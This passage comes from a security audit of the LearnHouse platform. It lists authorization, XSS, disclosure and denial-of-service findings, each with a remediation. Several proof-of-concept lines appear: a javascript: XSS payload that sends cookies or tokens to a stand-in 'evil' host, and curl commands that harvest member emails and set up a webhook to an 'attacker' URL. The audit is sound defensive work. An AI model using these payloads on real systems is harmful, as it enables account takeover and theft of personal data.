| F-31 | Info | OAuth `callbackUrl` in `router.push` not re-wrapped in `safeRedirectUrl` (credential-login path is); exploiting needs control of the victim's `LH_oauth_state` cookie (multi-tenant subdomain). | `apps/web/app/auth/callback/google/page.tsx:259` |
| F-32 | Info | `org.scripts` = arbitrary JS injected as live `<script>` on every org page — an intended admin capability, but becomes a cross-boundary stored-XSS lever when combined with F-01 (Maintainer) and is DOMPurify-"sanitized" only nominally (`ALLOWED_TAGS:['script']`). | `apps/web/components/OrgScripts/OrgScripts.tsx:48-76`; `services/orgs/orgs.py:490-492` |
| F-33 | Info | Course-planning forwards arbitrary user-supplied attachment URLs to the LLM provider (provider-side fetch, not host SSRF). | `services/ai/llm/client.py:69-99` |

---

## Controls verified present (not vulnerable) — so later stages don't re-chase them

Confirmed hardened during this stage (self-read + corroborated): JWT (HS256 pinned, `require exp+sub`, type/purpose gating, no default secret — fails closed <32 chars); session revocation + refresh rotation with replay detection; password reset / email verification / magic-link (bound tokens, 1h TTL, one-time, rate-limited); MFA (TOTP replay-protected, single-use backup codes, Fernet-encrypted); registration/profile **mass-assignment** (`is_superadmin`/`id`/`email_verified` stripped; role hard-coded to 4; re-verify on email change); API-token minting (rights ≤ creator, can't manage tokens, org-boundary incl. query-string, hashed+peppered); superadmin (EE-surface-gated, token creator re-checked); central RBAC (`check_resource_access`: role fallback gated on `is_public`, org-scoped roles, folder-aware media privacy, canonical-path access check); **path traversal** on content serving/streaming/upload (double-decode, `..`/NUL rejection, realpath+commonpath containment) — `content_files.py`, `local_content.py`, `stream.py`/`validate_video_path`, `upload_content._safe_content_path`; file upload (magic-byte validation, server-derived extension, SVG blocked, random stored names, zip-slip/zip-bomb caps); **SQL** (analytics `.format()` guarded by int-cast + `_validate_course_uuid`; audit per-user int-only; RAG pgvector fully parameterized; `_query_grade_distribution` bound `:org_id`); **SSRF** guard (private-range blocklist + post-connect peer-IP DNS-rebinding check) on webhooks/link-preview/custom-domains; assignment grading (students can't self-grade, answers frozen post-submit, server-side re-grade, deadline+max-retries enforced, answer-key/solution/hidden-tests stripped for learners); certificates unforgeable (server-side completion check, `secrets` credential ids); CSV-injection guard (`_csv_safe`) on analytics/audit exports; CORS pinned in single-tenant mode; internal-key routers fail-closed + constant-time; Resend inbound webhook Svix-verified; unsubscribe HMAC constant-time + recipient-bound; search parameterized + org-scoped + PII-projected; demo/dev gated; collab connect/read auth is real (JWT + API RBAC membership, fails closed); first-boot admin needs an env password and no runtime install route.

---

## Vulnerability classes

> Stage: **02 — Vulnerability-class review** (this session). Append-only; extends stages 00/01. Methodology: re-derived the router-level gating from `router.py`, then deep-read the always-on / anonymous-reachable surfaces (content serving, folders, orgs public reads, upload pipeline, RBAC core, JWT, SSRF guard, ffmpeg subprocess args, collab, nginx/Docker) and fanned out targeted sub-reviews of `apps/web`, the orgs subsystem, the content subsystems, and auth/tokens. Every finding below was **read and confirmed in source by this session** (file:line + excerpt + trace). New IDs continue from stage-01 (F-33). Findings that overlap a stage-01 root cause are marked and cross-referenced rather than re-counted.
>
> Net-new confirmed this stage: **F-34** (stored XSS, `javascript:` href sinks — the profile-link variant is exploitable by *any* registered user), **F-35** (unauth org-config/security-posture disclosure), **F-36** (cross-tenant/cross-cohort private+draft folder-content disclosure), **F-37** (Zapier ignores API-token rights → member-PII + exfil webhooks), plus lower-severity **F-38…F-43**. The rest of the audited surface corroborated stage-01's "heavily hardened" verdict (see the additions to *Controls verified present* at the end).

---

### F-34 — [High] Stored XSS via `javascript:` URIs at user-controlled `href` sinks that skip `safeHref` (3 sinks; profile variant = any registered user → admin ATO)

- **Affected feature:** user public profiles; org custom landing page; course "What you'll learn".
- **Root cause (shared):** the frontend ships a URL guard `safeHref()` (`apps/web/services/security/url.ts:39-50`) whose docstring says *"anything else (javascript:, data:, vbscript:, …) collapses to `'#'`"*, and applies it consistently (e.g. `components/Landings/LandingBlocks.tsx:169,222,283,344,379`, `Buttons/ButtonsExtension.tsx`). Three render sites bind an author/user-controlled URL field **directly** to an `<a href={…}>` without it. React 19.3.0 (`apps/web/package.json`) renders `javascript:` hrefs (only a dev-time warning), and there is **no CSP `script-src`** (only `frame-ancestors`, `apps/web/next.config.js:33-34`; nginx adds none — see F-21), so a click on the link executes script in the LearnHouse origin. The access/refresh tokens live in client JS (session context), so any such XSS escalates to authenticated same-origin API calls and token theft → account takeover.
- **Sink 1 — user profile links (the important one):** `apps/web/app/orgs/[orgslug]/(withmenu)/user/[username]/UserProfileClient.tsx:213-219`
  ```tsx
  <a key={linkIndex} href={link.url} target="_blank" rel="noopener noreferrer" …>
  ```
  Taint: the `profile` field is a free-form JSON `dict` on `User`/`UserUpdate` (`apps/api/src/db/users.py:22,50`). On profile update (`apps/api/src/services/users/users.py:572-593`), `profile` is **not** in `_PROTECTED_FIELDS` and is written verbatim via `setattr`; `_reject_urls_in_profile_fields` (`:541-546`) only scans the *display-name* fields (`username`/`first_name`/`last_name`), never `profile.links[].url`. `UserRead` intentionally exposes `profile` as public content (`db/users.py:84-97`) and the profile page renders it to any signed-in viewer.
  - **Permissions required:** **any registered user (role 4)** editing their own profile. Victim: any authenticated user who opens `/orgs/{slug}/user/{attacker}` (viewing requires a session) and clicks the link — *including instructors/org-admins/superadmins*.
  - **Why this is novel (not subsumed):** the two existing instructor/admin stored-XSS vectors require elevated roles — F-03 needs course-author (course UPDATE), F-32/`org.scripts` needs org-admin. F-34/profile lowers the barrier for stored XSS reaching an admin to **the lowest privilege tier on the platform** (a self-service account). That is a real expansion of the attack surface.
  - **PoC:** `PUT /api/v1/users/{own_uuid}` with `{"profile":{"sections":[{"type":"links","links":[{"title":"My site","url":"javascript:fetch('https://evil/?c='+encodeURIComponent(localStorage.getItem('…')||document.cookie))"}]}]}}` → save → DM an admin your profile link → on their click, script runs as them same-origin.
- **Sink 2 — custom landing buttons:** `apps/web/components/Landings/LandingCustom.tsx:147` (hero) and `:183` (text+image) render `href={button.link}`; the file does **not** even import `safeHref`, unlike the sibling `LandingBlocks.tsx`. Source: `org.config…customization.landing` (admin/maintainer-set, incl. `importLanding()` JSON). Victim: **unauthenticated public visitors** of the org home page. **Severity here: Low** — the required privilege (org-admin/maintainer) *already* has arbitrary-JS injection on every org page via `org.scripts` (stage-01 F-32), so this grants the attacker nothing new; it is a defense-in-depth/consistency regression.
- **Sink 3 — course "learnings" links:** `apps/web/app/orgs/[orgslug]/(withmenu)/course/[courseuuid]/course.tsx:524-527` renders `href={learning.link}` from `courseData.learnings` (author-set). Victim: learners/visitors. **Severity here: Low** — the required privilege (course author) already has the strictly-stronger auto-firing stored XSS of stage-01 F-03; this is a consistency fix.
- **Impact:** Sink 1 = **High** (stored XSS by any account → click-triggered ATO of higher-privileged viewers). Sinks 2–3 = Low (same privilege tier as F-32/F-03). Chains: F-34/profile → admin cookie/token theft → F-01/F-02 escalation.
- **Remediation:** wrap all three with `safeHref(...)` (mirroring `LandingBlocks.tsx`); additionally validate `profile.links[].url` scheme server-side in `update_user`. Consider moving the client token out of JS-readable storage.

---

### F-35 — [Medium] Unauthenticated disclosure of the full organization config (security posture, overrides, plan) via the public org-read endpoints

- **Affected feature:** public org read (used by signup/landing pages).
- **Location:**
  - `apps/api/src/services/orgs/orgs.py:108-144` `get_organization_by_slug` (comment: *"org read is public, no RBAC needed"*) and `:80-105` `get_organization_by_uuid`; both build the response via `_build_org_read_with_resolved` (`:56-77`), which serializes the **entire** stored config dict (plus `resolved_features`) into `OrganizationRead.config`.
  - Authorization is a no-op: `rbac_check(..., "read", ...)` returns `True` unconditionally (`apps/api/src/services/orgs/orgs.py:2082-2083`); the code's own comment (`:2078-2081`) warns *"Never guard org-scoped data that is not public (member lists, pending invites, **config secrets**) with rbac_check(..., 'read', ...)"* — which this path does.
  - Routers admit anonymous: `routers/orgs/orgs.py` `api_get_org_by_slug` / `api_get_org_by_uuid` (router mounted with `get_non_api_token_user`, which returns `AnonymousUser` rather than rejecting — `router.py:94-99`).
  - Leaked fields include `admin_toggles.security` → `require_2fa`, `require_2fa_grace_days`, `allowed_auth_methods`, `allow_central_session_sharing` (`apps/api/src/db/organization_config.py:142-166,379`), plus `overrides` (comp-grant notes), `plan`, and full `customization`.
- **Permissions required:** **none (unauthenticated)** — only the (public) org slug. Confirmed reachable in this deployment: `GET /api/v1/orgs/slug/default`.
- **PoC:** `curl https://TARGET/api/v1/orgs/slug/default` → response `config.config.admin_toggles.security` reveals whether 2FA is enforced and which sign-in methods are accepted; `config.config.plan`/`overrides` reveal billing/entitlement state.
- **Impact:** Cross-tenant recon primitive: an attacker enumerates each org's exact auth posture (e.g. *password enabled + `require_2fa:false`* → prime credential-stuffing/brute-force target, esp. combined with F-05 XFF rate-limit bypass), session-sharing policy, plan and internal override notes. Not credentials, but a direct targeting aid. Severity Medium.
- **Remediation:** return only the public subset the signup/landing UI needs (branding/customization/signup mode/fields); strip `admin_toggles.security`, `overrides`, `plan` and other internal keys for non-members — a dedicated public projection model distinct from the member/admin one.

---

### F-36 — [Medium] Cross-tenant / cross-cohort disclosure of PRIVATE and DRAFT folder contents via `GET /api/v1/folders/{folder_uuid}` (IDOR / broken object-level authz)

- **Affected feature:** library folders (polymorphic containers for courses/media/podcasts/communities/boards/playgrounds).
- **Location:** `apps/api/src/services/folders/folders.py:390-407` `get_folder`:
  ```python
  await check_resource_access(request, db_session, current_user, folder.folder_uuid, AccessAction.READ)
  include_private = not _is_anonymous(current_user)      # ← only "am I logged in?"
  return await _folder_to_read(db_session, folder, include_private=include_private)
  ```
  - `_is_anonymous` = `resolve_acting_user_id(current_user) == 0` (`:293-294`), so **every** authenticated caller gets `include_private=True`.
  - The correct sibling guard `_may_see_private` = `is_org_member(user_id, org_id)` (`:297-309`, docstring: *"being signed in somewhere must not unlock another tenant's library"*) is used by `get_folders` (`:563`), `get_org_root_items` (`:959`) and `search_library` (`:860`) — but **not** by `get_folder`.
  - With `include_private=True`, `_folder_to_read` returns **all** sub-folders (the `if not include_private and not sub.public: continue` filter at `:268` is skipped) and, via `_resolve_items` (`:198` filter skipped), **all** contained resources — serialized by `_public_resource_dump` (`:152-164`) as a **full model dump** (only `Media` is projected to hide `storage_key`). There is **no per-item `check_resource_access`** in this listing path.
  - Router: `routers/folders/folders.py:51-63` (`GET /{folder_uuid}`, `get_current_user` → admits any authenticated user).
- **Permissions required:** any authenticated user; **no membership in the target org and no usergroup/enrollment on the private items required.** (`check_resource_access(READ)` on the *folder* passes for any caller when the folder itself is `public`, because folders have no `published` field — RBAC `resource_access.py:292-302` allows public resources to all.)
- **PoC:**
  1. Learn a target org's **public** folder UUIDs: `GET /api/v1/folders/org/{orgId}/page/1/limit/50` (serves public folders to non-members).
  2. `GET /api/v1/folders/{public_folder_uuid}` → `subfolders[]` now includes `public:false` sub-folders and `items[]` includes private/draft courses, private media (name, embed `url`), private communities/boards/playgrounds — metadata the caller has no RBAC access to.
- **Impact:** In **multi-tenant** deployments: cross-tenant leak of another org's private library structure and private-resource metadata. In this **single-tenant** deployment: a within-org horizontal disclosure — any member (role 4) reads metadata of private (`public:false`) and unreleased resources that usergroup/enrollment/authorship gating is meant to hide. File *bytes* stay protected (serve endpoints re-check RBAC); UUIDs + metadata leak and aid further targeting. Severity Medium.
- **Remediation:** replace `include_private = not _is_anonymous(current_user)` with `include_private = await _may_see_private(current_user, folder.org_id, db_session)`, matching the sibling listing endpoints.

---

### F-37 — [Medium] Zapier integration ignores the API token's `rights` → full member-PII read + event-exfiltration webhooks (distinct code path from F-13)

- **Affected feature:** `/api/v1/integrations/zapier/*`.
- **Location:** `apps/api/src/routers/integrations/zapier.py:72-78` — the **only** authorization applied to every handler:
  ```python
  async def _zapier_context(current_user=Depends(get_current_user), db_session=…):
      api_user = _require_api_token(current_user)      # only: is it an APITokenUser?
      await _require_pro_plan(api_user.org_id, db_session)  # only: is the org Pro+?
      return api_user, db_session
  ```
  No handler consults `api_user.rights` (no `authorization_verify_api_token_permissions`). `zapier_list_users` (`:222-255`) returns `email`/`username`/`first_name`/`last_name` for every org member (`ZapierUserItem`, `:100-107`); `POST /subscriptions` (`:291-356`) creates a `WebhookEndpoint(source="zapier")` from a caller-supplied `target_url`.
- **Permissions required:** possession of **any** valid, non-expired org API token for a Pro+ org — *regardless of its configured rights*. Note there is **no `users` rights bucket at all** (`services/api_tokens/api_tokens.py` grantable buckets; `security/rbac/rbac.py` `authorization_verify_api_token_permissions`), so a token can never *legitimately* be scoped to read users, yet `/zapier/users` hands it over.
- **PoC:**
  ```
  curl -H "Authorization: Bearer lh_<narrow_token>" https://TARGET/api/v1/integrations/zapier/users        # every member email
  curl -H "Authorization: Bearer lh_<narrow_token>" -H 'Content-Type: application/json' \
       -d '{"target_url":"https://attacker/collect","event":"user_signed_up"}' \
       https://TARGET/api/v1/integrations/zapier/subscriptions                                              # future signup PII exfil
  ```
- **Impact:** Confidentiality breach of all members' PII from a token the org may have deliberately scoped down for a third party, plus a durable exfil channel (the `user_signed_up` webhook payload carries the new member's email/username). Same **class** as F-13 but a **separate router**, so it needs its own fix. Severity Medium.
- **Remediation:** enforce the token's `rights` per resource in `_zapier_context`/each handler (mirror the usergroups/assignments routers); gate `/users` behind a real permission or drop `email` from the response; require an explicit webhook/automation right for subscription creation.

---

### F-38 — [Low] Folder/library listings omit the `published` gate → draft (public-but-unpublished) courses/podcasts leak to anonymous / non-members

- **Location:** `apps/api/src/services/folders/folders.py:198` (`_resolve_items`) and `:268` (sub-folder filter): the "public view" filter keys **only** on `public`, never on `published`:
  ```python
  if not include_private and not getattr(resource, "public", False):
      continue
  ```
  Courses/podcasts carry a separate `published` field, and the dedicated listings gate anonymous access on `public == True AND published == True` (`services/courses/courses.py:316`; podcasts likewise). A `public=True, published=False` course/podcast placed in a public folder or at the org root is therefore returned to anonymous/non-member callers through `get_folders`, `get_org_root_items` and `search_library`.
- **Permissions required:** anonymous (for the metadata of a public-but-unpublished resource sitting in a public folder).
- **Impact:** Pre-release/draft course & podcast metadata disclosure via the library tree — the same content the resource's own listing endpoint hides. Related to stage-01 F-28 (draft disclosure) but a distinct code path (folder resolution). Severity Low.
- **Remediation:** in `_resolve_items` (and the sub-folder filter), for resource types with a `published` field additionally require `published` when `include_private` is False. (Playgrounds' `get_playground`, `services/playgrounds/playgrounds.py:262-274`, is the correct model — it explicitly hides drafts from non-owner/non-admin.)

---

### F-39 — [Low/Med] `DELETE /api/v1/orgs/{org_id}/users/all` has no last-admin guard → a Maintainer can remove every other admin (amplifies F-01)

- **Location:** `apps/api/src/services/orgs/users.py:714-761` `remove_all_users_from_org`. Gate is `rbac_check(..., "delete", ...)` (`:737`), which passes for `role_id ∈ {1,2}` (admin **or** maintainer — same `authorization_verify_based_on_org_admin_status` root cause as F-01). It preserves only the **caller** (`keep_user_id`, `:740`) and deletes all other `UserOrganization` rows — with **no** "keep at least one admin" check, unlike the siblings `remove_user_from_org` (`:570-580`) and `remove_batch_users_from_org` (`:681-687`) which both protect the last admin.
- **Permissions required:** org Maintainer (role 2) — a role the product defines as having no org-control authority.
- **PoC:** as a maintainer, `DELETE /api/v1/orgs/{org_id}/users/all` → every other member (including all admins) is removed; the maintainer is left as the sole privileged member (then trivially self-promotes via F-01).
- **Impact:** Destructive removal of all co-admins + org takeover by a maintainer; availability + governance. Severity Low/Medium (bounded by the F-01 root cause but a distinct missing control on this endpoint).
- **Remediation:** apply the same last-admin guard the sibling removers use, and restrict this endpoint to `ADMIN_ROLE_ID` (plus fix the `{1,2}==admin` equivalence per F-01).

---

### F-40 — [Low] Custom-domain verification tokens & inventory readable by any org member (reads gate on membership, writes on admin)

- **Location:** `apps/api/src/services/orgs/custom_domains.py` — `list_custom_domains` (`:345`), `get_custom_domain` (`:379`), `get_domain_verification_info` (`:410`) gate on `require_org_membership` only; `add`/`verify`/`delete` correctly gate on `require_org_admin` (`:269,466,516`). `CustomDomainRead.verification_token` (`apps/api/src/db/custom_domains.py:46`) is included in the read response, and `get_domain_verification_info` also returns the exact TXT record value.
- **Permissions required:** any authenticated regular member (role 4) of a Standard+ org.
- **Impact:** Authorization asymmetry — a non-admin member learns the DNS verification token/TXT value and full custom-domain inventory. Low (the token is only actionable by a party that controls the domain's DNS).
- **Remediation:** require admin for domain reads (at minimum for `verification_token`/verification-info), matching the write operations.

---

### F-41 — [Low] Unauthenticated invite-code lookup via `GET /api/v1/orgs/{org_id}/invites/code/{invite_code}` (relies on the `read` no-op; broken authz contract)

- **Location:** `apps/api/src/services/orgs/invites.py:272` — `await rbac_check(request, org.org_uuid, current_user, "read", db_session)` (a no-op, per F-35); router `routers/orgs/orgs.py:1192-1213` admits anonymous (`get_current_user`) and its OpenAPI contract even advertises `403: Caller is not an organization administrator`, which the code never enforces. The sibling list endpoints (`invites.py:207`, `users.py:1151-1177`) *do* require admin.
- **Permissions required:** none (unauthenticated), **but** the caller must already know the 8-char invite code (generated with `secrets.choice`, `.isalnum()`-validated → not enumerable and no Redis-wildcard injection).
- **Impact:** An unauthenticated party holding the join secret can read the code object (`usergroup_id`, creating admin's `user_uuid`, type, timestamps). Low (confidentiality bounded by needing the secret); primarily a broken-authorization-contract/consistency defect directly contradicting the codebase's own guidance.
- **Remediation:** gate on `is_org_admin`/`require_org_admin` like the list endpoints (the OAuth/signup flow calls the service directly at `routers/auth.py:747`, so the router endpoint can be admin-gated without breaking signup).

---

### F-42 — [Low] Password-reset code delivered in the URL query string (Referer / browser-history leak)

- **Location:** `apps/api/src/services/users/emails.py:481,526` — `reset_url = f"{base_url}/reset?email={safe_email}&resetCode={safe_code_param}"`.
- **Permissions required:** unauthenticated (the reset requester); impact is on the victim whose reset link leaks.
- **Impact:** The single-use reset code lands in browser history and is exposed via the `Referer` header to any third-party resource loaded by the `/reset` page. Mitigated by one-time use + 1h TTL + per-email rate limits, so severity Low.
- **Remediation:** deliver the code in the request body of a POST (or a short-lived server-side session keyed by an opaque path segment) rather than a query parameter; set `Referrer-Policy: no-referrer` on the reset page (also see F-21).

---

### F-43 — [Low] Open redirect in `/redirect_from_auth` via attacker-set `LH_custom_domain` cookie (chain-dependent)

- **Location:** `apps/web/proxy.ts:440-479`. The `?next` param is correctly origin-checked, **but** the comparison base is derived from the non-HttpOnly `LH_custom_domain` cookie: `base = customDomain ? \`${protocol}//${customDomain}\` : req.url`; `baseOrigin = new URL(base).origin`; a `next` whose origin equals `baseOrigin` is honored. If the attacker can set `LH_custom_domain` in the victim's browser (feasible only in multi-tenant where cookies are `Domain=.apex`-scoped and the attacker already has JS on a sibling subdomain — e.g. chained with F-34), `/redirect_from_auth?next=/x` 302-redirects to `https://<attacker-domain>/x`.
- **Permissions required:** a cookie-write foothold on a sibling subdomain (chain).
- **Impact:** Post-auth open redirect usable for phishing / OAuth-return theft. Severity Low (constrained; defense-in-depth). In this single-tenant deployment it is not reachable (no custom-domain cookie in play).
- **Remediation:** validate `LH_custom_domain` against the backend's registered custom-domain list before trusting it as a redirect base, or always build the redirect against `req.url`'s own origin.

---

### Additional controls verified this stage (corroborating stage-01; not vulnerable)

Confirmed by direct read this stage: **ffmpeg** subprocess calls (`video_processing.py`, `hls_transcode.py`, `captions.py`) use argument-list form (no `shell=True`) on server-generated `content/…`-prefixed paths — no command/argument injection; **no SSTI** (no template engine / `render_template*` / `from_string` in the API), **no XXE** (no XML parsing of user input), **no unsafe deserialization** (no `pickle`/`yaml.load`/`marshal` of request data); **JWT** decode pins `algorithms=[HS256]` + `require ["exp","sub"]`, secret validated ≥32 chars at boot with no default (no `none`/alg-confusion); **webhook SSRF** dispatch is exemplary (`follow_redirects=False`, `resolve_and_validate_url` before + `assert_connected_peer_allowed` after, gzip-bomb cap, org-scoped selection); **upload pipeline** (`security/file_validation.py`, `services/utils/upload_content.py`) does per-type magic-byte validation, blocks SVG, derives the stored extension from the validated MIME (client cannot control it), random UUID names (no overwrite), size caps + zip-bomb guard, `_safe_content_path` realpath+commonpath containment; **block media** create handlers reject anonymous and enforce course UPDATE; **audit** dossier endpoints enforce caller-org-admin + target-in-org (int-only SQL `.format`); **analytics** `.format()` is int/strict-regex-guarded and Tinybird-bound; **playgrounds** enforce owner/admin/usergroup + explicit draft-hiding (the correct model F-36/F-38 should follow); **RBAC core** (`resource_access.py`) is strict (writes require authorship/admin; anonymous gated on public+published; superadmin explicit); **collab** JWT+membership auth is real; **magic-link consume** validates a signed same-origin `redirect_to` and HTML-escapes error text; **demo `/enter`** only grants admin on the sandboxed `is_demo` org and is gated on demo mode (off here). The folders write paths (`update_folder` etc.) correctly gate on `check_resource_access(UPDATE)` before returning `include_private=True`, so the F-36 defect is isolated to the read path `get_folder`.

---

## Disabled business features

> Stage: **03 — Disabled-by-default business features** (this session). Append-only; extends stages 00–02. Methodology: enumerated every feature toggle and its default across (a) instance config/env — `apps/api/config/config.yaml`, `config/config.py`, and the `LEARNHOUSE_*` env flags; (b) the per-org config model `apps/api/src/db/organization_config.py` (legacy v1 `OrgFeatureConfig` + current v2 `AdminToggles`) and its resolver `apps/api/src/security/features_utils/resolve.py`; (c) router wiring in `apps/api/src/router.py`. For each **business/productivity** feature that is OFF by default I traced the surface enabling it activates and looked for auth / injection / SSRF / DoS defects reachable by a non-admin, unauthenticated, or other-org principal. **Security toggles were deliberately skipped** per the stage rubric (2FA policy `require_2fa`, `allowed_auth_methods`, `allow_central_session_sharing`, CSRF, the SSRF guard, `SECURITY__TRUST_PROXY_HEADERS`, dev-mode). Four background sub-audits (podcasts; boards+playgrounds REST; code-exec/Judge0; analytics/Tinybird) fed this section; every cited line was re-read in source by this session. New IDs continue from stage-02 (F-43).
>
> Net-new this stage: **F-44** (Judge0 code-exec — any authed user → unbounded arbitrary sandbox exec, no course binding), **F-45** (boards enabled → public-board member **emails** leak to anonymous), **F-46** (Tinybird enabled → org-member analytics-dashboard poisoning), **F-47** (podcasts toggle enforced on only 4/17 endpoints + 1 GB in-RAM audio-upload DoS), **F-48** (boards/playgrounds feature gates **fail open** on body-param AI routes). Plus enablement cross-references for the existing AI / boards / playgrounds findings, and a "checked & hardened" list.

### Important defaults nuance (so later stages aren't misled)

A **freshly-created org gets v2 config** — `OrganizationConfigV2Base(config_version="2.0", plan="free")` at `apps/api/src/services/orgs/orgs.py:305-309` and `apps/api/src/services/setup/setup.py:548`. Its `AdminToggles()` default every per-org feature to `disabled=False` (`db/organization_config.py:169-182`), so in OSS mode `resolve_feature` returns `enabled = not admin_disabled = True` (`security/features_utils/resolve.py:150-153`). **Therefore boards / podcasts / playgrounds are actually ON by default for a v2 org**, even though the legacy v1 models still declare `enabled=False` (`db/organization_config.py:40,78,83,88`). Net: the per-org feature switches are a *disable* control in practice, not a shipped-off control — an admin who runs an LMS with boards/podcasts/playgrounds is the normal case, and the interesting direction is "admin (or the product default) has the feature ON → attacker exploits the surface", plus "admin tries to turn it OFF but the gate is incomplete" (F-47, F-48). The features that are **genuinely OFF until an operator turns them on** are the **instance-level integrations**: AI (`is_ai_enabled=false`), Judge0 code-exec (`judge0_config` unset), Tinybird analytics (`tinybird_config.api_url=""`), HLS streaming (`LEARNHOUSE_HLS_ENABLED` off), custom domains (`custom_domain=false`), nudges (`LEARNHOUSE_NUDGES_ENABLED` off), demo (`LEARNHOUSE_DEMO_ENABLED` off). Every finding below is framed as **conditional on the feature being enabled**, which is the property the stage cares about regardless of the shipped default direction. **Assignments** deserves a specific callout: the v1 model declares `AssignmentOrgConfig.enabled=False` (`db/organization_config.py:40`) but `assignments` is hard-coded into `ALWAYS_ON_FEATURES` (`resolve.py:16`, returns `enabled:True` unconditionally at `:122-123`) and the router carries no feature gate (`router.py:211-216`, `routers/courses/assignments.py:60`) — so the assignments "disable" toggle is **dead**: the surface is always live regardless of config. (Not scored as a new vuln; it means F-28 / assignment surface is unconditionally reachable.)

---

### F-44 — [High, integration off-by-default] Enabling Judge0 code execution grants any authenticated user unbounded arbitrary sandbox code-exec with no course binding (+ no size/rate limits)

- **Flag**: `judge0_config` / env `LEARNHOUSE_JUDGE0_API_URL` (default: **unset** → `judge0_config = None`) — parsed `apps/api/src/config/config.py:540-555`; `apps/api/config/config.yaml` ships **no `judge0_config:` block at all**, and no `.env` sets it. Runtime gate `apps/api/src/routers/code_execution.py:70-77` raises `503 "Code execution is not configured. Set LEARNHOUSE_JUDGE0_API_URL."` while unset. **No per-org toggle** — one global value gates the whole feature.
- **What it enables**: the Judge0 sandbox integration for interactive coding exercises — `POST /api/v1/code/execute`, `POST /api/v1/code/execute-batch`, `POST /api/v1/code/upload-sqlite`, plus `/api/v1/code/submissions/*`.
- **New attack surface**: `apps/api/src/routers/code_execution.py` execute / execute-batch / upload-sqlite handlers; router-level dep is only `require_authenticated_user` (`router.py:360-372`, rejects anonymous + API tokens).
- **Potential vuln**:
  - **Arbitrary code-exec with no resource binding.** `execute_code` (`routers/code_execution.py:288-320`) performs a course-access check (`_require_course_access(..., "read")`) **only inside** the `if language_id == SQL_LANGUAGE_ID and body.sqlite_db_path:` branch (`:304-308`). For any other `language_id` (Python/C/bash/…) — or SQL without a sqlite path — control falls straight to `_submit_single(judge0_cfg, language_id, source_code, body.stdin, additional_files_b64)` (`:317-319`) with **no course / enrollment / org / activity binding whatsoever**. Same shape in `execute_batch` (`:336-415`). So once Judge0 is configured, every registered user gets a free arbitrary-language execution sandbox; on an open-registration org, that is effectively anyone. Isolation rests **entirely** on the Judge0 sandbox and where its host sits on the network.
  - **No request-size cap.** `ExecuteRequest` / `ExecuteBatchRequest` / `AdditionalFile` (`routers/code_execution.py:42-67`) declare `source_code`, `stdin`, and per-file `content` as unbounded `str`, and `additional_files` as an unbounded list — no `Field(max_length=…)`. nginx allows 6 GB bodies (stage-01 F-20). The whole body is read into memory and zipped (`_make_additional_files_zip`, `:238-245`) → memory-exhaustion / Judge0 cost-amplification.
  - **No rate limit.** Neither `code_execution.py` nor `code_submissions.py` imports `services/security/rate_limiting`; nothing bounds submission *rate*, so a single user drives unbounded fan-out/cost to Judge0. (`code_submissions.py:/save` also stores an arbitrary `source_code`+`results` JSON with no size or activity-ownership validation → self-owned storage-fill.)
  - Not SSRF: the Judge0 URL is server-config-only (`routers/code_execution.py:256`), no user-controlled `callback_url`. SQLite read/upload traversal is well-defended (realpath+commonpath, symlink-TOCTOU-closed) — see "checked" list.
- **Who can trigger**: **any authenticated user** (session cookie). Non-admin; no course membership required for the non-SQL path.
- **Exploit sketch**: operator sets `LEARNHOUSE_JUDGE0_API_URL` to add coding exercises. A signed-up student sends `POST /api/v1/code/execute {"language_id":71,"source_code":"import os;print(os.listdir('/'))","stdin":""}` — runs in the sandbox with no course context; repeats with a ~1 GB `additional_files[].content` and a tight loop to exhaust worker memory / Judge0 quota. Any sandbox-escape or SSRF *from inside* Judge0 (a separate product) is then reachable by every account.
- **Remediation**: require a course/activity binding (and enrollment/read RBAC) on the non-SQL execute paths too, or restrict `/code/execute*` to activity-scoped calls; add `Field(max_length=…)` caps on `source_code`/`stdin`/`content` and a length cap on `additional_files`; add per-user rate limiting; ensure the Judge0 host is network-isolated.

---

### F-45 — [Medium] Enabling boards leaks the full member roster (incl. **email**) of any *public* board to anonymous / cross-org callers

- **Flag**: `boards` admin toggle — v2 `admin_toggles.boards.disabled` (`db/organization_config.py:174`), legacy v1 `boards.enabled` (`:83`). Enforced at router level by `require_boards_feature` (`apps/api/src/routers/boards/boards.py:36`), which resolves org_id from the path `board_uuid` and checks `resolve_feature("boards")` — so this endpoint **is** behind the boards toggle.
- **What it enables**: collaborative Yjs boards and the board REST surface `/api/v1/boards/*`.
- **New attack surface**: `GET /api/v1/boards/{board_uuid}/members` → `get_board_members`.
- **Potential vuln**: `apps/api/src/services/boards/boards.py:410-443` authorizes with **only a board READ check** (`check_resource_access(..., AccessAction.READ)`, `:417`). Boards are configured `has_published_field=False` (`apps/api/src/security/rbac/config.py:61-69`), so RBAC grants **anonymous** READ to any `public=True` board (`security/rbac/resource_access.py:212-221`, `_check_anonymous_read_access`); the board router admits anonymous (`get_non_api_token_user`). The response then returns **every member's `email`** (plus username, avatar, user_uuid) — `BoardMemberRead.email` is a declared response field (`apps/api/src/db/boards.py:91`), populated at `services/boards/boards.py:438`. The endpoint's own OpenAPI description says *"The current user must be a member of the board"* (`routers/boards/boards.py:178-179`), a contract the code never enforces. Board *listing* is correctly `require_org_membership`-gated (`boards.py:105`); this per-board endpoint is the outlier (contrast `get_playground_usergroups`, which does 401-on-anonymous + manage-rights).
- **Who can trigger**: **unauthenticated** (for any `public=True` board); any authenticated user of any other org likewise.
- **Exploit sketch**: an org enables boards and a teacher shares a class board publicly (`public=True`). Attacker fetches `GET /api/v1/boards/{public_board_uuid}/members` with no auth → harvests the email address of every member (students + staff) of that board — a ready-made phishing/credential-stuffing list, amplified by F-35 (auth-posture recon) and F-05 (rate-limit bypass).
- **Remediation**: gate `get_board_members` on `require_org_membership` / board-membership (as the description promises and `get_boards_by_org` does), and drop `email` from the roster projection for non-privileged callers.

---

### F-46 — [Medium] Enabling the Tinybird analytics integration lets any org member poison the admin dashboards via `POST /analytics/events` (forged event properties; behavioral-PII egress)

- **Flag**: `tinybird_config.api_url` (default: **`""`**) — `apps/api/config/config.yaml:110-114` ("Set api_url to enable analytics automatically"), parsed at `apps/api/src/config/config.py:524-538` (empty → `tinybird_config = None`). `track()` short-circuits when off (`apps/api/src/services/analytics/analytics.py:50-52`) and read/dashboards raise `503` (`:145-147`), so the whole pipeline is a no-op until `api_url` is set.
- **What it enables**: analytics event ingestion + org-admin dashboards + CSV/JSON export, backed by the external Tinybird service.
- **New attack surface**: `POST /api/v1/analytics/events` (`ingest_frontend_event`).
